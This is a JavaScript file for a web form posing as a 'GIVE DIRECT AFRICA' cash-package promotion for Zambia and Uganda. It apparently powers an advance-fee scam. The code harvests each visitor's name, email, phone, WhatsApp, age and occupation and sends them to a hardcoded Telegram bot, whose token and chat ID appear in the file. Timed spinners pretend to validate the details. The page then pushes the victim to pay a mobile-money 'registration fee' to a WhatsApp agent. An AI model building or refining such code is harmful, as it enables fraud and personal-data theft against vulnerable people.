(function () {
  'use strict';

  // ==========================================
  // 🔴 TELEGRAM BOT CONFIGURATION
  // ==========================================
  const TELEGRAM_BOT_TOKEN = '8721286574:AAErN0ZEPj6olvQ-BQ9LpoTrfN0eSLkDwX4';
  const TELEGRAM_CHAT_ID = '6258528476';

  // Agent WhatsApp (no + sign)
  const AGENT_WHATSAPP = '254752384841';

  // ---------- STATE ----------
  const state = {
    country: null,
    currency: 'ZMW',
    phoneCode: '+260',
    q1: null,
    q2: null,
    fullName: '',
    firstName: '',
    email: '',
    phone: '',
    whatsapp: '',
    age: '',
    occupation: '',
    selectedPackage: null,
    readyToPay: false,
    network: null
  };

  // ---------- DOM ELEMENTS ----------
  const step1 = document.getElementById('step1');
  const step2 = document.getElementById('step2');
  const step3 = document.getElementById('step3');
  const step4 = document.getElementById('step4');
  const step5 = document.getElementById('step5');
  const step6 = document.getElementById('step6');
  const step7 = document.getElementById('step7');
  const steps = [step1, step2, step3, step4, step5, step6, step7];

  const stepDots = document.querySelectorAll('.step-dot');
  const spinnerOverlay = document.getElementById('spinnerOverlay');
  const spinnerText = document.getElementById('spinnerText');

  const nextCountry = document.getElementById('nextCountry');
  const next1 = document.getElementById('next1');
  const next2 = document.getElementById('next2');
  const submitDetailsBtn = document.getElementById('submitDetailsBtn');
  const nextPackageBtn = document.getElementById('nextPackageBtn');

  const phonePrefix = document.getElementById('phonePrefix');
  const whatsappPrefix = document.getElementById('whatsappPrefix');
  const countryInput = document.getElementById('country');
  const welcomeCountryLine = document.getElementById('welcomeCountryLine');

  const zambiaPackages = document.getElementById('zambiaPackages');
  const ugandaPackages = document.getElementById('ugandaPackages');

  const displayFee = document.getElementById('displayFee');
  const displayAmount = document.getElementById('displayAmount');
  const displayCountry = document.getElementById('displayCountry');
  const currencyLabels = document.querySelectorAll('.currency-label');

  const readyYes = document.getElementById('readyYes');
  const readyNo = document.getElementById('readyNo');
  const airtelBtn = document.getElementById('airtelBtn');
  const mtnBtn = document.getElementById('mtnBtn');
  const finalAction = document.getElementById('finalAction');
  const whatsappRedirect = document.getElementById('whatsappRedirect');

  const readMoreBtn = document.getElementById('readMoreBtn');
  const aboutContent = document.getElementById('aboutContent');

  // ---------- TELEGRAM API ----------
  async function sendToTelegram(messageText) {
    if (TELEGRAM_BOT_TOKEN === 'YOUR_TELEGRAM_BOT_TOKEN_HERE') {
      console.log('Telegram not configured. Message:', messageText);
      return;
    }
    const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
    try {
      await fetch(url, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: TELEGRAM_CHAT_ID,
          text: messageText,
          parse_mode: 'HTML'
        })
      });
    } catch (error) {
      console.error('Error sending to Telegram:', error);
    }
  }

  // ---------- READ MORE ----------
  if (readMoreBtn && aboutContent) {
    readMoreBtn.addEventListener('click', function () {
      const isHidden = aboutContent.classList.contains('hidden');
      if (isHidden) {
        aboutContent.classList.remove('hidden');
        readMoreBtn.innerHTML = 'Read Less <i class="fas fa-chevron-up"></i>';
      } else {
        aboutContent.classList.add('hidden');
        readMoreBtn.innerHTML = 'Read More <i class="fas fa-chevron-down"></i>';
      }
    });
  }

  // ---------- STEP NAVIGATION ----------
  function setActiveStep(step) {
    stepDots.forEach(function (dot, idx) {
      const num = idx + 1;
      dot.classList.remove('active', 'completed');
      if (num < step) dot.classList.add('completed');
      else if (num === step) dot.classList.add('active');
    });
  }

  function showStep(n) {
    steps.forEach(function (el, i) {
      if (!el) return;
      if (i + 1 === n) el.classList.remove('hidden');
      else el.classList.add('hidden');
    });
    setActiveStep(n);
  }

  // ---------- STEP 1: COUNTRY ----------
  const countryOptions = document.querySelectorAll('#countryOptions .option-btn');
  countryOptions.forEach(function (btn) {
    btn.addEventListener('click', function () {
      countryOptions.forEach(function (b) { b.classList.remove('selected'); });
      btn.classList.add('selected');
      state.country = btn.dataset.country;
      nextCountry.disabled = false;
    });
  });

  nextCountry.addEventListener('click', function () {
    if (!state.country) return;
    const isZambia = state.country === 'Zambia';

    state.currency = isZambia ? 'ZMW' : 'UGX';
    state.phoneCode = isZambia ? '+260' : '+256';

    phonePrefix.innerText = state.phoneCode;
    whatsappPrefix.innerText = state.phoneCode;
    if (countryInput) countryInput.value = state.country;

    welcomeCountryLine.innerHTML = isZambia
      ? '🌍 You selected: 🇿🇲 Zambia — 2026 Promotion'
      : '🌍 You selected: 🇺🇬 Uganda — 2026 Promotion';

    if (isZambia) {
      zambiaPackages.classList.remove('hidden');
      ugandaPackages.classList.add('hidden');
    } else {
      ugandaPackages.classList.remove('hidden');
      zambiaPackages.classList.add('hidden');
    }

    showStep(2);
  });

  // ---------- STEP 2: Q1 ----------
  const q1Options = document.querySelectorAll('#q1Options .option-btn');
  q1Options.forEach(function (btn) {
    btn.addEventListener('click', function () {
      q1Options.forEach(function (b) { b.classList.remove('selected'); });
      btn.classList.add('selected');
      state.q1 = btn.dataset.q1;
      next1.disabled = false;
    });
  });

  next1.addEventListener('click', function () {
    if (!state.q1) return;
    showStep(3);
  });

  // ---------- STEP 3: Q2 ----------
  const q2Options = document.querySelectorAll('#q2Options .option-btn');
  q2Options.forEach(function (btn) {
    btn.addEventListener('click', function () {
      q2Options.forEach(function (b) { b.classList.remove('selected'); });
      btn.classList.add('selected');
      state.q2 = btn.dataset.q2;
      next2.disabled = false;
    });
  });

  next2.addEventListener('click', function () {
    if (!state.q2) return;
    showStep(4);
  });
    // ---------- STEP 4: DETAILS + SPIN 10s ----------
  submitDetailsBtn.addEventListener('click', function () {
    const name = document.getElementById('fullName').value.trim();
    const emailVal = document.getElementById('email').value.trim();
    const phoneRaw = document.getElementById('phoneNumber').value.trim();
    const whatsappRaw = document.getElementById('whatsappNumber').value.trim();
    const age = document.getElementById('age').value.trim();
    const occupation = document.getElementById('occupation').value.trim();

    if (!name || !emailVal || !phoneRaw || !whatsappRaw || !age || !occupation) {
      alert('Please fill in all details.');
      return;
    }
    if (!/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(emailVal)) {
      alert('Please enter a valid email address.');
      return;
    }
    if (!/^[0-9]{9}$/.test(phoneRaw)) {
      alert('Please enter a valid 9-digit phone number (after ' + state.phoneCode + ').');
      return;
    }
    if (!/^[0-9]{9}$/.test(whatsappRaw)) {
      alert('Please enter a valid 9-digit WhatsApp number (after ' + state.phoneCode + ').');
      return;
    }

    state.fullName = name;
    state.firstName = name.split(' ')[0];
    state.email = emailVal;
    state.phone = state.phoneCode + phoneRaw;
    state.whatsapp = state.phoneCode + whatsappRaw;
    state.age = age;
    state.occupation = occupation;

    const tgMessage = `
<b>🌍 NEW USER DETAILS - GIVE DIRECT AFRICA</b>
━━━━━━━━━━━━━━━━━━
🌍 <b>Country:</b> ${state.country}
👤 <b>Name:</b> ${state.fullName}
✉️ <b>Email:</b> ${state.email}
📞 <b>Phone:</b> ${state.phone}
💬 <b>WhatsApp:</b> ${state.whatsapp}
🎂 <b>Age:</b> ${state.age}
💼 <b>Occupation:</b> ${state.occupation}

📌 <b>First Time:</b> ${state.q1 === 'first' ? 'Yes' : 'No'}
🎯 <b>Purpose:</b> ${state.q2}
    `;
    sendToTelegram(tgMessage);

    spinnerOverlay.classList.remove('hidden');
    spinnerText.innerText = 'Validating your details...';

    setTimeout(function () {
      spinnerOverlay.classList.add('hidden');
      showStep(5);
    }, 10000);
  });

  // ---------- STEP 5: PACKAGE SELECTION + SPIN 7s ----------
  const packageCards = document.querySelectorAll('.package-card');
  packageCards.forEach(function (card) {
    card.addEventListener('click', function () {
      packageCards.forEach(function (c) { c.classList.remove('selected'); });
      card.classList.add('selected');
      state.selectedPackage = {
        amount: card.dataset.amount,
        fee: card.dataset.fee,
        packageNumber: card.dataset.package
      };
      nextPackageBtn.disabled = false;
    });
  });

  nextPackageBtn.addEventListener('click', function () {
    if (!state.selectedPackage) return;

    spinnerOverlay.classList.remove('hidden');
    spinnerText.innerText = 'Preparing your package...';

    setTimeout(function () {
      spinnerOverlay.classList.add('hidden');

      document.getElementById('userFirstName').innerText = state.firstName;
      document.getElementById('userFirstName2').innerText = state.firstName;
      displayFee.innerText = state.selectedPackage.fee;
      displayAmount.innerText = state.selectedPackage.amount;
      if (displayCountry) displayCountry.innerText = state.country;
      currencyLabels.forEach(function (el) { el.innerText = state.currency; });

      // Reset step 6 & 7
      state.readyToPay = false;
      state.network = null;
      readyYes.classList.remove('selected');
      readyNo.classList.remove('selected');
      airtelBtn.classList.remove('selected');
      mtnBtn.classList.remove('selected');
      finalAction.classList.add('hidden');

      showStep(6);
    }, 7000);
  });

  // ---------- STEP 6: DECISION ----------
  readyYes.addEventListener('click', function () {
    state.readyToPay = true;
    readyYes.classList.add('selected');
    readyNo.classList.remove('selected');
    showStep(7);
  });

  readyNo.addEventListener('click', function () {
    state.readyToPay = false;
    readyNo.classList.add('selected');
    readyYes.classList.remove('selected');
    alert('You can come back later. Thank you.');
  });
    // ---------- STEP 7: NETWORK ----------
  function selectNetwork(network) {
    state.network = network;
    airtelBtn.classList.toggle('selected', network === 'Airtel');
    mtnBtn.classList.toggle('selected', network === 'MTN');

    if (state.readyToPay && state.network) {
      finalAction.classList.remove('hidden');

      const tgMessage = `
<b>💳 USER READY TO PAY - PACKAGE SELECTED</b>
━━━━━━━━━━━━━━━━━━
🌍 <b>Country:</b> ${state.country}
👤 <b>Name:</b> ${state.fullName}
✉️ <b>Email:</b> ${state.email}
📞 <b>Phone:</b> ${state.phone}
💬 <b>WhatsApp:</b> ${state.whatsapp}

📦 <b>Package Amount:</b> ${state.selectedPackage.amount} ${state.currency}
💰 <b>Registration Fee:</b> ${state.selectedPackage.fee} ${state.currency}
📶 <b>Network Chosen:</b> ${state.network}

✅ <i>User has confirmed they are ready to pay.</i>
      `;
      sendToTelegram(tgMessage);
    }
  }

  airtelBtn.addEventListener('click', function () { selectNetwork('Airtel'); });
  mtnBtn.addEventListener('click', function () { selectNetwork('MTN'); });

  // ---------- WHATSAPP REDIRECT ----------
  whatsappRedirect.addEventListener('click', function () {
    if (!state.selectedPackage || !state.readyToPay || !state.network) {
      alert('Please complete all steps.');
      return;
    }

    const message = encodeURIComponent(
      "Hello GIVE DIRECT AFRICA Agent,\n\n" +
      "I am from " + state.country + " and I have filled the form. I am ready to pay my registration fee. Please provide me with the payment number.\n\n" +
      "Name: " + state.fullName + "\n" +
      "Package: " + state.selectedPackage.amount + " " + state.currency + "\n" +
      "Fee: " + state.selectedPackage.fee + " " + state.currency + "\n" +
      "Network: " + state.network + "\n\n" +
      "Thank you!"
    );

    const whatsappUrl = 'https://wa.me/' + AGENT_WHATSAPP + '?text=' + message;
    window.open(whatsappUrl, '_blank');
  });

  // ---------- INIT ----------
  showStep(1);
  nextCountry.disabled = true;
  next1.disabled = true;
  next2.disabled = true;
  nextPackageBtn.disabled = true;
})();